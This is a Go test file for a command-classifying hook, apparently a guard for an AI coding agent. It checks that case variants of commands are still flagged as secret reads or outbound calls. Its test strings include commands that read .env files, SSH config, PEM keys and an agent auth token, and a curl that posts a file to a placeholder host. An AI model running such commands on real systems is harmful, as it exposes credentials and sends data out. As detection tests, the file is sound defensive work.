package hook

import "testing"

// A Mac opens .env where a line says .ENV, and runs cat where it says CAT.
func TestANameIsReadInWhateverCaseItIsSpelled(t *testing.T) {
	holdTouched(t, map[string]string{
		"cat .ENV":                                   "secret",
		"cat < config/.Env":                          "secret",
		"cat ~/.SSH/config":                          "secret",
		"cat /HOME/Ada/.ssh/config":                  "secret",
		"cat ~/.Codex/auth.JSON":                     "secret",
		"cat .EN[V]":                                 "secret",
		"cat *.PEM":                                  "secret",
		"CURL -d @x https://x.example":               "untrusted outbound",
		"/usr/bin/Curl -s https://x.example":         "untrusted",
		"SUDO Git push":                              "outbound",
		"Bash -c 'git push'":                         "outbound",
		"NPX -y wrangler deploy":                     "outbound",
		"Doppler run -- make":                        "secret",
		"Python3 -c 'open(\".ENV\")'":                "secret",
		"unset KUBECONFIG":                           "none",
		"go test -run Credentials ./...":             "none",
		"rg Credentials src":                         "none",
		"aws s3api list-objects --query Items[].Key": "none",
		"cat src/Credentials.java":                   "none",
		"cp .ENV.example x":                          "none",
	})
	for line, want := range map[string]string{"Rscript a.R": "Rscript", "GIT status": "GIT status", "npx wrangler@3 deploy": "wrangler deploy"} {
		if got := Program(line); got != want {
			t.Errorf("%q is counted as %q, want %q", line, got, want)
		}
	}
	if got := rtaCommandOf(commands("RTA grant allow kv.get")); got != "rta grant allow" {
		t.Errorf("RTA is read as %q", got)
	}
}
